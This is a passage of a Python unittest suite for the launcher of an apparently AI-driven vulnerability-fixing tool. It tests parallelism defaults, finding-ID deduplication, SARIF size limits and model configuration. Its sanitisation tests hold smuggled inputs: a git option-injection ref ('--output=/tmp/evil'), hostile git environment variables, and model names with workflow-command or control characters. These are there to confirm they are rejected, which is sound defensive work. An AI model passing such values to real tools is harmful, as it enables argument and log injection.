          {"max_workers": max_workers, "timeout_seconds": timeout_seconds}
      )
      return orig_run_parallel(
          tasks,
          max_workers=max_workers,
          timeout_seconds=timeout_seconds,
          **kwargs,
      )

    launcher.run_parallel = spied_run_parallel  # type: ignore[assignment]

    self.cache.put_scan_meta(
        ScanMetadata(
            base_ref="main",
            head_sha="sha123",
            finding_ids=("finding-001",),
        )
    )
    self.cache.put_bytes(
        "tasks/fix-finding-001/output/finding.diff", b"--- a\n+++ b\n"
    )
    self.cache.put_receipt(
        "fix-finding-001",
        ExecutionReceipt(
            status="SUCCESS",
            exit_code=0,
            command="fix",
            task_id="fix-finding-001",
            started_at="2026-10-30T00:00:00Z",
            completed_at="2026-10-30T00:00:01Z",
        ),
    )

    list(launcher.fix())
    self.assertEqual(len(observed_calls), 1)
    self.assertEqual(observed_calls[0]["max_workers"], 6)
    self.assertEqual(observed_calls[0]["timeout_seconds"], 3333)

  def test_verify_defaults_max_workers_and_timeout_from_launcher_config(self):
    config = LauncherConfig(max_parallel=7, verify_timeout_seconds=2222)
    launcher = _TestLauncher(cache=self.cache, config=config)

    observed_calls = []
    orig_run_parallel = launcher.run_parallel

    def spied_run_parallel(
        tasks, max_workers=None, timeout_seconds=None, **kwargs
    ):
      observed_calls.append(
          {"max_workers": max_workers, "timeout_seconds": timeout_seconds}
      )
      return orig_run_parallel(
          tasks,
          max_workers=max_workers,
          timeout_seconds=timeout_seconds,
          **kwargs,
      )

    launcher.run_parallel = spied_run_parallel  # type: ignore[assignment]

    sarif_doc = {
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {"name": "CodeMender"}},
            "results": [{"ruleId": "R1", "properties": {"status": "VERIFIED"}}],
        }],
    }
    self.cache.put_bytes(
        "tasks/verify-finding-001/output/finding-001.sarif",
        json.dumps(sarif_doc).encode("utf-8"),
    )
    self.cache.put_receipt(
        "verify-finding-001",
        ExecutionReceipt(
            status="SUCCESS",
            exit_code=0,
            command="verify",
            task_id="verify-finding-001",
            started_at="2026-10-30T00:00:00Z",
            completed_at="2026-10-30T00:00:01Z",
        ),
    )

    list(launcher.verify(self.repo_dir, finding_ids=["finding-001"]))
    self.assertEqual(len(observed_calls), 1)
    self.assertEqual(observed_calls[0]["max_workers"], 7)
    self.assertEqual(observed_calls[0]["timeout_seconds"], 2222)


class TestBug08RobustnessAndInputSanitization(unittest.TestCase):
  r"""Tests for BUG-08: Duplicate findings, regex \Z, git env scrub, SARIF limits, ParallelResult."""

  def setUp(self):
    self.temp_dir = tempfile.TemporaryDirectory()
    self.cache_dir = Path(self.temp_dir.name)
    self.cache = LocalArtifactCache(self.cache_dir)
    self.launcher = _TestLauncher(cache=self.cache)

    # Setup repo fixture for git rev-parse tests
    self.repo_dir = self.cache_dir / "repo"
    self.repo_dir.mkdir()
    subprocess.run(
        ["git", "init"], cwd=self.repo_dir, check=True, capture_output=True
    )
    subprocess.run(
        ["git", "config", "user.name", "Tester"],
        cwd=self.repo_dir,
        check=True,
    )
    subprocess.run(
        ["git", "config", "user.email", "tester@example.com"],
        cwd=self.repo_dir,
        check=True,
    )
    (self.repo_dir / "file.txt").write_text("hello")
    subprocess.run(["git", "add", "file.txt"], cwd=self.repo_dir, check=True)
    subprocess.run(
        ["git", "commit", "-m", "init"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )

  def tearDown(self):
    self.temp_dir.cleanup()

  def test_deduplicate_finding_ids_preserves_order(self):
    scan_meta = ScanMetadata(
        base_ref="main",
        head_sha="a" * 40,
        finding_ids=("finding-001", "finding-002", "finding-003"),
    )
    self.cache.put_scan_meta(scan_meta)

    selected = self.launcher._resolve_selection(
        ["finding-002", "finding-001", "finding-002", "finding-001"], None
    )
    self.assertEqual(selected, ["finding-002", "finding-001"])

  def test_deduplicate_finding_ids_does_not_produce_duplicate_tasks(self):
    scan_meta = ScanMetadata(
        base_ref="main",
        head_sha="a" * 40,
        finding_ids=("finding-001", "finding-002"),
    )
    self.cache.put_scan_meta(scan_meta)
    self.cache.put_bytes("findings/finding-001.sarif", b"{}")

    run_tasks = []

    def fake_run_parallel(tasks, **kwargs):
      del kwargs
      for t in tasks:
        run_tasks.append(t)
        receipt = ExecutionReceipt(
            status="SUCCESS",
            exit_code=0,
            command="fix",
            task_id=t.task_id,
            started_at="2026-11-01T00:00:00Z",
            completed_at="2026-11-01T00:01:00Z",
        )
        self.cache.put_bytes(
            f"tasks/{t.task_id}/output/finding-001.diff", b"+patch\n"
        )
        yield ParallelResult(
            key=t.key, task_id=t.task_id, receipt=receipt, exit_code=0
        )

    self.launcher.run_parallel = fake_run_parallel  # type: ignore[assignment]
    outcomes = list(
        self.launcher.fix(
            finding_ids=["finding-001", "finding-001", "finding-001"]
        )
    )
    self.assertEqual(len(outcomes), 1)
    self.assertEqual(len(run_tasks), 1)
    self.assertEqual(outcomes[0].finding_id, "finding-001")

  def test_finding_id_with_trailing_newline_rejected(self):
    with self.assertRaises(ValidationError):
      self.launcher.fix(finding_ids=["finding-001\n"])
    with self.assertRaises(ValidationError):
      self.launcher.verify(self.repo_dir, finding_ids=["finding-001\n"])
    with self.assertRaises(ValidationError):
      self.launcher.fix(finding_ids=["finding-001\r\n"])

  def test_git_rev_parse_ignores_outer_git_env(self):
    hostile_env = {
        "GIT_DIR": "/tmp/nonexistent-git-dir-12345",
        "GIT_WORK_TREE": "/tmp/nonexistent-work-tree-12345",
        "GIT_INDEX_FILE": "/tmp/nonexistent-index-12345",
        "GIT_OBJECT_DIRECTORY": "/tmp/nonexistent-obj-12345",
        "GIT_COMMON_DIR": "/tmp/nonexistent-common-12345",
    }
    with mock.patch.dict(os.environ, hostile_env):
      head_sha = _resolve_head_sha(self.repo_dir)
      self.assertTrue(bool(head_sha))
      self.assertEqual(len(head_sha), 40)
      ref_sha = _resolve_ref_sha(self.repo_dir, "HEAD")
      self.assertEqual(ref_sha, head_sha)
      self.assertEqual(
          _resolve_ref_sha(self.repo_dir, "--output=/tmp/evil"), ""
      )
      self.assertEqual(_resolve_ref_sha(self.repo_dir, "-invalid"), "")

  def test_oversized_sarif_raises_launcher_error(self):
    receipt = ExecutionReceipt(
        status="SUCCESS",
        exit_code=0,
        command="find-diff",
        task_id="find",
        started_at="2026-11-01T00:00:00Z",
        completed_at="2026-11-01T00:01:00Z",
    )
    self.cache.put_receipt("find", receipt)
    oversized_sarif = b"{" + b" " * (_MAX_ARTIFACT_BYTES + 1024) + b"}"
    self.cache.put_bytes("tasks/find/output/report.sarif", oversized_sarif)

    with self.assertRaises(LauncherError) as ctx:
      self.launcher.find(self.repo_dir, base_ref="HEAD")
    self.assertIn(
        "SARIF report exceeds maximum allowed size", str(ctx.exception)
    )

    v_receipt = ExecutionReceipt(
        status="SUCCESS",
        exit_code=0,
        command="verify",
        task_id="verify-finding-001",
        started_at="2026-11-01T00:00:00Z",
        completed_at="2026-11-01T00:01:00Z",
    )
    self.cache.put_receipt("verify-finding-001", v_receipt)
    self.cache.put_bytes(
        "tasks/verify-finding-001/output/finding-001.sarif", oversized_sarif
    )

    with self.assertRaises(LauncherError) as ctx:
      list(self.launcher.verify(self.repo_dir, finding_ids=["finding-001"]))
    self.assertIn(
        "SARIF report exceeds maximum allowed size", str(ctx.exception)
    )

  def test_parallel_result_error_defaults_to_empty_string(self):
    r1 = ParallelResult(key="k1")
    self.assertEqual(r1.error, "")

    r2 = ParallelResult(key="k2", error=None)
    self.assertEqual(r2.error, "")

    r3 = ParallelResult(
        key="k3", exit_code=3, error="Should be cleared on code 3"
    )
    self.assertEqual(r3.error, "")

    rec = ExecutionReceipt(
        status="FAILURE",
        exit_code=3,
        command="fix",
        task_id="fix-1",
        started_at="2026-11-01T00:00:00Z",
        completed_at="2026-11-01T00:01:00Z",
        error="No patch generated (exit 3 NO_FIX)",
    )
    r4 = ParallelResult(key="k4", receipt=rec, error="err")
    self.assertEqual(r4.exit_code, 3)
    self.assertEqual(r4.error, "")


class TestModelConfig(unittest.TestCase):
  """Tests `ModelConfig` validation, precedence, and per-command resolution."""

  def test_direct_constructor_validates_all_fields(self):
    from launcher.base import ModelConfig

    cfg = ModelConfig(
        default="gemini-4-neon",
        find="gemini-3.8-flash",
        fix="gemini-4-hydrogen",
        verify="gemini-4-carbon-cyber-permissive",
    )
    self.assertEqual(cfg.for_command("find-diff"), "gemini-3.8-flash")
    self.assertEqual(cfg.for_command("find"), "gemini-3.8-flash")
    self.assertEqual(cfg.for_command("fix"), "gemini-4-hydrogen")
    self.assertEqual(
        cfg.for_command("verify"), "gemini-4-carbon-cyber-permissive"
    )
    self.assertEqual(cfg.for_command("unknown"), "gemini-4-neon")

    for kwargs, expected_var in (
        ({"default": "bad!"}, "CM_MODEL"),
        ({"find": ""}, "CM_FIND_MODEL"),
        ({"fix": " gemini-4-neon "}, "CM_FIX_MODEL"),
        ({"verify": "-bad"}, "CM_VERIFY_MODEL"),
    ):
      with self.subTest(kwargs=kwargs):
        with self.assertRaisesRegex(ValueError, expected_var):
          ModelConfig(**kwargs)

  def test_from_env_precedence_whitespace_and_fail_closed(self):
    from launcher.base import ModelConfig

    # CODEMENDER_INPUT_* > CODEMENDER_* > CM_*; whitespace-only falls back
    cfg = ModelConfig.from_env({
        "CM_MODEL": "gemini-3.8-flash",
        "CODEMENDER_MODEL": "  gemini-4-neon  ",
        "CODEMENDER_INPUT_MODEL": "   ",
        "CM_FIND_MODEL": "gemini-4-hydrogen",
        "CODEMENDER_FIND_MODEL": "",
        "CODEMENDER_INPUT_FIND_MODEL": "",
        "CM_FIX_MODEL": "gemini-3.8-flash",
        "CODEMENDER_FIX_MODEL": "gemini-4-argon",
        "CODEMENDER_INPUT_FIX_MODEL": "gemini-4-neon",
        "CODEMENDER_VERIFY_MODEL": "gemini-4-carbon-cyber-permissive",
    })
    self.assertEqual(cfg.for_command("find-diff"), "gemini-4-hydrogen")
    self.assertEqual(cfg.for_command("fix"), "gemini-4-neon")
    self.assertEqual(
        cfg.for_command("verify"), "gemini-4-carbon-cyber-permissive"
    )
    self.assertEqual(cfg.for_command("unknown"), "gemini-4-neon")

    # Fail-closed even when higher-precedence var is valid and lower is invalid
    with self.assertRaisesRegex(ValueError, "CM_MODEL"):
      ModelConfig.from_env({
          "CODEMENDER_MODEL": "gemini-4-neon",
          "CM_MODEL": "bad model!",
      })

    # Multiple invalid vars aggregated + non-string value handled without TypeError
    with self.assertRaises(ValueError) as ctx:
      ModelConfig.from_env({
          "CODEMENDER_FIND_MODEL": "bad find!",
          "CM_FIX_MODEL": 123,  # type: ignore[dict-item]
          "CM_VERIFY_MODEL": "bad\x00verify",
      })
    msg = str(ctx.exception)
    self.assertIn("CODEMENDER_FIND_MODEL", msg)
    self.assertIn("CM_FIX_MODEL", msg)
    self.assertIn("CM_VERIFY_MODEL", msg)


class TestModelUsageReporting(unittest.TestCase):
  """Tests Zone 1 validation, aggregation, and mismatch reporting for models."""

  def test_parse_task_model_usage_enforces_bounds_and_validation(self):
    from launcher.base import (
        _MAX_MODEL_USAGE_BYTES,
        _MAX_MODELS_PER_TASK,
        parse_task_model_usage,
    )

    valid_payload = json.dumps({
        "schema_version": 1,
        "models": [
            "gemini-4-neon",
            "gemini-3.8-flash",
            "gemini-4-neon",
            "::error::bad",
            "bad\nmodel",
            123,
            "",
        ],
    }).encode("utf-8")
    self.assertEqual(
        parse_task_model_usage(valid_payload),
        ("gemini-4-neon", "gemini-3.8-flash"),
    )

    # Oversized payload rejected
    oversized = b" " * (_MAX_MODEL_USAGE_BYTES + 1)
    self.assertEqual(parse_task_model_usage(oversized), ())

    # Malformed / wrong shapes rejected
    for bad in (b"", b"not-json", b"[]", b'{"models": "gemini-4-neon"}', b"\xff"):
      self.assertEqual(parse_task_model_usage(bad), ())

    # Cardinality capped
    many = json.dumps(
        {"models": [f"gemini-model-{i}" for i in range(_MAX_MODELS_PER_TASK + 5)]}
    ).encode("utf-8")
    self.assertEqual(len(parse_task_model_usage(many)), _MAX_MODELS_PER_TASK)

  def test_model_usage_report_aggregation_and_mismatch_warnings(self):
    from launcher.base import ModelUsageReport, TaskModelUsage

    report = ModelUsageReport.from_tasks([
        TaskModelUsage(
            task_id="find",
            mode="find",
            requested="gemini-4-neon",
            used=("gemini-4-neon",),
        ),
        TaskModelUsage(
            task_id="fix-finding-001",
            mode="fix",
            requested="gemini-4-argon",
            used=("gemini-4-argon", "gemini-3.8-flash"),
        ),
        TaskModelUsage(
            task_id="verify-finding-001",
            mode="verify",
            requested="gemini-4-hydrogen",
            used=("gemini-3.8-flash",),
        ),
    ])

    self.assertTrue(report.has_records)
    self.assertEqual(
        report.models_used,
        ("gemini-4-neon", "gemini-4-argon", "gemini-3.8-flash"),
    )
    self.assertIs(report.modes["find"].matched, True)
    self.assertIs(report.modes["fix"].matched, False)
    self.assertIs(report.modes["verify"].matched, False)

    full = report.to_dict()
    self.assertEqual(full["schema_version"], 1)
    self.assertIn("tasks", full["modes"]["find"])
    compact = report.to_compact_dict()
    self.assertNotIn("tasks", compact["modes"]["find"])

    summary = report.format_log_summary()
    self.assertIn("find=gemini-4-neon (requested: gemini-4-neon)", summary)
    self.assertIn("fix=gemini-4-argon,gemini-3.8-flash", summary)

    warnings = report.mismatch_warnings()
    self.assertEqual(len(warnings), 2)
    self.assertIn("fallback", warnings[0])
    self.assertIn("gemini-4-hydrogen", warnings[1])
    self.assertIn("gemini-3.8-flash", warnings[1])

  def test_empty_used_or_unrequested_produces_no_mismatch_warning(self):
    from launcher.base import ModelUsageReport, TaskModelUsage

    report = ModelUsageReport.from_tasks([
        TaskModelUsage(
            task_id="find", mode="find", requested=None, used=("gemini-3.8-flash",)
        ),
        TaskModelUsage(
            task_id="fix-001", mode="fix", requested="gemini-4-neon", used=()
        ),
    ])
    self.assertIsNone(report.modes["find"].matched)
    self.assertIsNone(report.modes["fix"].matched)
    self.assertEqual(report.mismatch_warnings(), [])

  def test_launcher_run_worker_records_validated_model_usage(self):
    from launcher.base import Launcher, LauncherConfig, ModelConfig

    class _StubLauncher(Launcher):

      def _dispatch_worker(
          self,
          task_id: str,
          timeout_seconds: int | None = None,
          *,
          model: str | None = None,
      ) -> int:
        del task_id, timeout_seconds, model
        return EXIT_OK

    with tempfile.TemporaryDirectory() as tmp:
      cache = LocalArtifactCache(Path(tmp) / "cache")
      launcher = _StubLauncher(
          cache=cache,
          config=LauncherConfig(models=ModelConfig(find="gemini-4-neon")),
      )
      cache.put_manifest(
          "find",
          RunManifest(command="find-diff", task_id="find", base_ref="HEAD"),
      )
      cache.put_bytes(
          "tasks/find/output/models.json",
          json.dumps({"schema_version": 1, "models": ["gemini-4-neon"]}).encode(
              "utf-8"
          ),
      )
      cache.put_receipt(
          "find",
          ExecutionReceipt(
              status="SUCCESS",
              exit_code=EXIT_OK,
              command="find-diff",
              task_id="find",
              started_at="2026-10-30T00:00:00Z",
              completed_at="2026-10-30T00:00:01Z",
              artifacts={"models": "tasks/find/output/models.json"},
          ),
      )
      launcher.run_worker("find")
      report = launcher.model_usage_report()
      self.assertEqual(report.models_used, ("gemini-4-neon",))
      self.assertEqual(report.modes["find"].requested, "gemini-4-neon")
      self.assertIs(report.modes["find"].matched, True)


if __name__ == "__main__":
  unittest.main()
